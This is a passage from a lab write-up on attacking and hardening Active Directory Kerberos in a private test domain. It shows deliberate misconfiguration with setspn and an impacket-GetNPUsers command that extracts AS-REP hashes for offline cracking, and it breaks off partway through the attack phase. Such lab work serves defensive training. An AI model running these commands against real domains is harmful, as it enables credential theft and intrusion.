# Active Directory Kerberos Exploitation & Blue-Team Hardening Lab

## Executive Summary
This project demonstrates end-to-end attack simulation, SIEM/Event Log detection, and Group Policy remediation for two high-impact Active Directory Kerberos vulnerabilities: **AS-REP Roasting (MITRE ATT&CK T1558.004)** and **Kerberoasting (MITRE ATT&CK T1558.003)**. Using a virtualized enterprise domain (`NagLab.local`), I simulated credential extraction from a Kali Linux attack machine, analyzed Windows Security telemetry (Event ID 4769) to identify RC4 encryption downgrades (`0x17`), and implemented defense-in-depth Group Policy hardening to eliminate offline password cracking vectors.

---

## Lab Architecture & Environment

| Component | Hostname / Identifier | IP Address | OS / Platform | Role |
| :--- | :--- | :--- | :--- | :--- |
| **Domain Controller** | `DC-01.NagLab.local` | `10.0.2.3` | Windows Server 2022 | AD DS, DNS, KDC, Audit Logging |
| **Attack Machine** | `kali` | `10.0.2.x` | Kali Linux | Impacket Suite (`GetNPUsers`, `GetUserSPNs`) |
| **Target Account 1** | `NagLab\svc_asrep` | — | Domain User | Configured with *Do not require Kerberos preauthentication* |
| **Target Account 2** | `NagLab\svc_sql` | — | Domain Service Account | Registered SPN: `MSSQLSvc/dc-01.NagLab.local:1433` |

---

## Phase 1: Attack Surface Configuration
To replicate common enterprise misconfigurations, two domain accounts were provisioned in Active Directory Users and Computers (`dsa.msc`):

1. **Pre-Authentication Bypass (`svc_asrep`):** Enabled the *"Do not require Kerberos preauthentication"* flag under Account Options, permitting unauthenticated attackers to request encrypted AS-REP material for offline brute-forcing.
2. **Service Principal Name Binding (`svc_sql`):** Registered a Microsoft SQL Server Service Principal Name (SPN) to a standard domain user account, making its password hash retrievable via any authenticated domain user's TGS request:
   ```cmd
   setspn -U -S MSSQLSvc/dc-01.NagLab.local:1433 NagLab\svc_sql

---

## Phase 2: Red-Team Exploitation (MITRE ATT&CK T1558)

### 1. AS-REP Roasting (`T1558.004`)
Using `impacket-GetNPUsers`, I queried `DC-01` (`10.0.2.3`) for `svc_asrep` without supplying domain credentials and extracted the encrypted TGT material (`$krb5asrep$23$`) in Hashcat-ready format:
```bash
echo "svc_asrep" > users.txt
impacket-GetNPUsers NagLab.local/ -usersfile users.txt -format hashcat -dc-ip 10.0.2.3




